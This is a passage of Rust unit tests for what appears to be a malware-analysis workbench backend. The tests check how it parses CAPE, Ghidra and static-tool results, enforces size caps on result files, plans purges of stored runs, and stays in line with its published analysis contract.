        for field in ["queued", "running", "failed"] {
            assert_eq!(types(&queue["properties"]["counts"]["properties"][field]), BTreeSet::from(["integer"]), "{field}");
            assert_eq!(types(&capes["properties"][field]), BTreeSet::from(["integer"]), "{field}");
        }
        assert_eq!(types(&queue["properties"]["counts"]["properties"]["completed"]), BTreeSet::from(["integer"]));
    }
}

#[cfg(test)]
mod named_result_tests {
    #[test]
    fn results_are_read_by_age_and_size_not_by_the_folders_total() {
        let since = results_since_ms("2026-12-27T00:00:00Z");
        let made = since + 3_600_000;
        // However much the folder already holds, a new result is read.
        assert!(is_result_since("windows-new.json", 1_000_000, Some(made + 1), since));
        assert!(is_result_since("linux-new.json", MAX_SPOOL_READ_BYTES, None, since));
        assert!(!is_result_since("windows-old.json", 1, Some(since - 1), since));
        assert!(!is_result_since("windows-huge.json", MAX_SPOOL_READ_BYTES + 1, Some(made), since));
        assert!(!is_result_since("status.json", 1, Some(made), since));
        assert_eq!(results_since_ms("not a time"), 0);
    }

    use super::*;

    /// #4667: "capa timed out" used to read as "0 capa capabilit(ies)".
    #[test]
    fn a_static_run_without_a_capa_answer_does_not_say_zero() {
        let partial = serde_json::json!({"capa_capabilities": null, "floss_strings": 271, "format": "PE", "static_coverage": "partial"});
        assert_eq!(statictools_summary(&partial), "no capa result; 271 FLOSS string(s); format PE; partial: a tool failed or could not be refreshed");
        let complete = serde_json::json!({"capa_capabilities": 0, "floss_strings": 3, "format": "ELF", "static_coverage": "complete"});
        assert_eq!(statictools_summary(&complete), "0 capa capabilit(ies); 3 FLOSS string(s); format ELF");
    }

    #[test]
    fn names_the_result_by_its_hash() {
        let body = br#"{"exit_status":"ok","completed_at":"2026-11-29T01:00:00+00:00"}"#;
        let sha = "a".repeat(64);
        let value = named_result_from_body(body, &sha).expect("valid json");
        assert_eq!(value["sha256"], sha.as_str());
        assert_eq!(value["exit_status"], "ok");
    }

    #[test]
    fn a_result_above_the_old_list_cap_still_parses() {
        // Ghidra results routinely exceed 1 MiB (the live one that stalled was 1.4 MB).
        let pad = "x".repeat(2 << 20);
        let body = format!(r#"{{"exit_status":"ok","pad":"{pad}"}}"#);
        assert!(body.len() > 1024 * 1024);
        let value = named_result_from_body(body.as_bytes(), &"c".repeat(64)).expect("parses");
        assert_eq!(value["exit_status"], "ok");
    }

    #[test]
    fn an_oversized_result_is_never_read() {
        // #4196: the live CAPE result was 87 MB. Its size alone decides; the
        // body is not read (the closure would panic) and nothing is parsed.
        let size = 87_208_255;
        let result = named_result_from(size, Some(1_796_094_467_000), &"c".repeat(64), || {
            panic!("an oversized result must not be read")
        });
        let NamedResult::TooLarge { size: seen, modified } = result else {
            panic!("expected TooLarge, got {result:?}");
        };
        assert_eq!(seen, size);
        assert!(modified.starts_with("2026-12-01T03:07:47"), "{modified}");
    }

    #[test]
    fn a_result_that_grew_past_the_cap_after_the_stat_is_too_large() {
        let result = named_result_from(10, None, &"c".repeat(64), || Ok((b"{".to_vec(), MAX_RESULT_READ_BYTES + 1)));
        assert!(matches!(result, NamedResult::TooLarge { .. }), "{result:?}");
    }

    #[test]
    fn a_call_trace_is_skipped_not_built() {
        // A CAPE-shaped result whose bulk is a behavior call trace: only the
        // envelope comes back, with the signature count.
        let call = r#"{"timestamp":"2026-12-01 03:01:02,123","api":"NtClose","status":true,"return":"0x00000000","arguments":[{"name":"Handle","value":"0x0000012c"}]}"#;
        let calls = vec![call; 20_000].join(",");
        let body = format!(
            r#"{{"exit_status":"ok","completed_at":"2026-12-01T03:07:47+00:00","score":10.0,"category":"file","signatures":[{{"name":"a"}},{{"name":"b"}}],"report":{{"behavior":{{"processes":[{{"calls":[{calls}]}}]}}}}}}"#
        );
        assert!(body.len() > 2 << 20);
        let NamedResult::Found(value) = named_result_from(body.len() as u64, None, &"d".repeat(64), || Ok((body.clone().into_bytes(), body.len() as u64))) else {
            panic!("a result within the cap is found");
        };
        let keys: Vec<&str> = value.as_object().unwrap().keys().map(String::as_str).collect();
        assert!(!keys.contains(&"report"), "{keys:?}");
        assert_eq!(value["signatures"], 2);
        let (state, _, summary) = cape_outcome(&value);
        assert_eq!(state, "completed");
        assert_eq!(summary, "malscore 10.0; 2 signature(s); file");
    }

    #[test]
    fn an_oversized_result_fails_its_child_instead_of_looping() {
        let mut child = WorkbenchChild {
            analyzer_id: "cape".into(),
            state: "running".into(),
            created_at: "2026-12-01T03:07:00+00:00".into(),
            attempts: 1,
            ..Default::default()
        };
        let result = NamedResult::TooLarge { size: 87_208_255, modified: "2026-12-01T03:07:47+00:00".into() };
        assert!(fail_on_oversized(&mut child, &result, "2026-12-01T03:08:00+00:00"));
        assert_eq!(child.state, "failed");
        assert!(child.reason.contains("84 MiB") && child.reason.contains("32 MiB"), "{}", child.reason);
        assert!(!child.cancelable);

        // An oversized result older than the child belongs to an earlier run.
        let mut newer = WorkbenchChild { state: "running".into(), created_at: "2026-12-01T04:00:00+00:00".into(), ..Default::default() };
        assert!(!fail_on_oversized(&mut newer, &result, "2026-12-01T04:01:00+00:00"));
        assert_eq!(newer.state, "running");
    }

    #[test]
    fn a_body_that_is_not_json_is_none() {
        assert!(named_result_from_body(b"not json", &"b".repeat(64)).is_none());
    }

    #[test]
    fn cape_outcome_reads_the_workers_result_envelope() {
        let (state, reason, summary) = cape_outcome(&json!({
            "exit_status": "ok", "score": 6.5, "category": "file",
            "signatures": [{"name": "a"}, {"name": "b"}],
        }));
        assert_eq!((state.as_str(), reason.as_str()), ("completed", ""));
        assert_eq!(summary, "malscore 6.5; 2 signature(s); file");

        let (state, _, summary) = cape_outcome(&json!({"exit_status": "ok", "score": null, "signatures": []}));
        assert_eq!(state, "completed");
        assert_eq!(summary, "malscore unscored; 0 signature(s); file");

        let (state, reason, summary) =
            cape_outcome(&json!({"exit_status": "error", "error": "isolation gate failed"}));
        assert_eq!((state.as_str(), reason.as_str(), summary.as_str()), ("failed", "isolation gate failed", ""));
        let (_, reason, _) = cape_outcome(&json!({"exit_status": "error"}));
        assert_eq!(reason, "CAPE analysis failed");
    }

    #[test]
    fn cape_requests_cancel_through_the_cape_spool() {
        assert!(matches!(marker_root("cape"), Some(Root::CapeRequests)));
    }


    /// APIARY#5382: the static tools result is a document of its own in the
    /// report files' index. It goes with its own run, and only then.
    #[tokio::test]
    async fn a_purge_removes_the_static_tools_document_with_its_own_result_only() {
        use crate::run_purge::Artifact;
        let asked = std::sync::Arc::new(std::sync::Mutex::new(Vec::<(String, String)>::new()));
        let seen = asked.clone();
        let app = axum::Router::new().fallback(move |method: axum::http::Method, uri: axum::http::Uri, body: String| {
            seen.lock().unwrap().push((format!("{method} {}", uri.path().replace("%3A", ":")), body));
            async { axum::Json(json!({"result": "deleted", "deleted": 1})) }
        });
        let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.expect("bind stub");
        let url = format!("http://{}", listener.local_addr().expect("stub addr"));
        tokio::spawn(async move { axum::serve(listener, app).await.ok() });
        let state = crate::page_rollup_tests::state_at(&url);
        let sha = "d".repeat(64);
        let sent = |artifact: Artifact| {
            let (state, asked) = (state.clone(), asked.clone());
            async move {
                asked.lock().unwrap().clear();
                delete_index_docs(&state, &WorkbenchRun::default(), &[artifact], &json!({})).await;
                let found = asked.lock().unwrap().iter().filter(|(line, _)| line.contains("/ghidra-report-artifacts-v1/")).cloned().collect::<Vec<_>>();
                found
            }
        };
        let ghidra = sent(Artifact::GhidraResult { sha256: sha.clone() }).await;
        assert_eq!(ghidra.len(), 1, "{ghidra:?}");
        assert!(ghidra[0].0.ends_with("/_delete_by_query"), "{ghidra:?}");
        let query: Value = serde_json::from_str(&ghidra[0].1).unwrap();
        assert_eq!(query["query"]["bool"]["must_not"], json!([{"term": {"kind": "statictools"}}]), "{query}");
        let alone = sent(Artifact::StatictoolsResult { sha256: sha.clone() }).await;
        assert_eq!(alone.len(), 1, "{alone:?}");
        assert_eq!(alone[0].0, format!("DELETE /ghidra-report-artifacts-v1/_doc/{sha}:statictools"));
    }

    #[test]
    fn a_purge_plan_covers_every_analyzer_and_spares_shared_or_older_results() {
        use crate::run_purge::Artifact;
        let sha = "d".repeat(64);
        let child = |id: &str, job: &str| WorkbenchChild { analyzer_id: id.into(), job: job.into(), created_at: "2026-12-01T10:00:00+00:00".into(), ..Default::default() };
        let run = WorkbenchRun {
            id: format!("run_{}", "e".repeat(64)),
            payload_sha256: sha.clone(),
            children: vec![
                child("linux-sandbox", "linux-20261201T100500Z-dddddddddddd"),
                child("browser-check", "windows-20261201T100600-dddddddddddd"),
                child("cape", ""),
                child("ghidra", ""),
                child("revdeck", ""),
                child("statictools", ""),
                child("deterministic", ""),
            ],
            tools: vec![
                crate::run_tools::ToolRef { sha256: "1".repeat(64), name: "a.exe".into(), ..Default::default() },
                crate::run_tools::ToolRef { sha256: "2".repeat(64), name: "b.exe".into(), ..Default::default() },
            ],
            ..Default::default()
        };
        let mut others = Referenced::default();
        others.results.insert(("revdeck".into(), sha.clone()));
        others.tools.insert("2".repeat(64));
        let done = |_: Root, suffix: &str, _: &str| match suffix {
            "_ghidra.json" => Some("2026-12-01T09:00:00+00:00".to_string()), // older than the run
            _ => Some("2026-12-01T10:30:00+00:00".to_string()),
        };
        let (artifacts, kept) = plan_artifacts(&run, &others, done);
        assert_eq!(
            artifacts,
            vec![
                Artifact::LinuxJob { job: "linux-20261201T100500Z-dddddddddddd".into() },
                Artifact::WindowsJob { job: "windows-20261201T100600-dddddddddddd".into() },
                Artifact::CapeResult { sha256: sha.clone() },
                Artifact::StatictoolsResult { sha256: sha.clone() },
                Artifact::Tool { sha256: "1".repeat(64) },
            ]
        );
        assert_eq!(kept.len(), 3, "{kept:?}");
        assert!(kept.iter().any(|k| k.contains("predates")));
        assert!(kept.iter().any(|k| k.contains("revdeck")));
        assert!(kept.iter().any(|k| k.contains("b.exe")));
    }

    /// The analysis workers' published file (`contracts/analysis/`): the
    /// backend asks for runs, names their states and finds their results the
    /// same way, and every field it settles a run by is in the result's schema.
    #[test]
    fn the_analysis_contract_is_the_one_this_backend_speaks() {
        const COMMON: &[&str] = &["exit_status", "error", "requested_at", "completed_at"];
        let runs: Value = serde_json::from_str(include_str!("../contracts/analysis/runs.json")).unwrap();
        assert_eq!(runs["format"], 1);
        // 2.0: a count without an answer is null, a nested file that was not stored has no
        // hash, and a run in which no tool answered is an error. `statictools_summary` and
        // `payload_static` read results of 1.x and 2.x.
        assert_eq!(runs["version"].as_str().unwrap().split('.').next(), Some("2"), "a new first number means a removed or changed field");
        let expected: [(&str, Root, &str, &[&str], &str); 3] = [
            (
                "ghidra",
                Root::GhidraRequests,
                ".request",
                &["functions", "imports", "findcrypt", "revdeck"],
                include_str!("../contracts/analysis/ghidra-result.schema.json"),
            ),
            (
                "statictools",
                Root::GhidraRequests,
                STATICTOOLS_SUFFIX,
                &["capa_capabilities", "floss_strings", "static_coverage", "format"],
                include_str!("../contracts/analysis/statictools-result.schema.json"),
            ),
            (
                "revdeck",
                Root::RevdeckRequests,
                ".request",
                &["revdeck"],
                include_str!("../contracts/analysis/revdeck-result.schema.json"),
            ),
        ];
        assert_eq!(runs["runs"].as_array().unwrap().len(), expected.len(), "a run kind this backend doesn't know");
        for (route, requests, suffix, fields, schema) in expected {
            let run = runs["runs"].as_array().unwrap().iter().find(|run| run["route"] == route).unwrap_or_else(|| panic!("no {route}"));
            assert_eq!(run["request"]["dir"], requests.env(), "{route}");
            assert_eq!(run["request"]["name"], format!("{{sha256}}{suffix}"), "{route}");
            assert_eq!(run["request"]["options"], json!({}), "{route}: this backend sends no options");
            let states: Value = MARKER_STATES.iter().map(|(name, state, _)| (name.replacen(".request", suffix, 1), json!(state))).collect::<serde_json::Map<_, _>>().into();
            assert_eq!(run["states"], states, "{route}");
            let (results, ending) = hash_result(route).unwrap();
            assert_eq!(run["result"]["dir"], results.env(), "{route}");
            assert_eq!(run["result"]["name"], format!("{{sha256}}{ending}"), "{route}");
            let schema: Value = serde_json::from_str(schema).unwrap();
            assert!(schema["required"].as_array().unwrap().contains(&json!("sha256")), "{route}: a result is found by its sha256");
            for field in COMMON.iter().chain(fields) {
                assert!(RESULT_FIELDS.iter().any(|(name, _)| name == field), "{field} is no longer read; drop it here");
                assert!(schema["properties"].get(field).is_some(), "{route}: the schema has no {field}");
            }
        }
    }
}
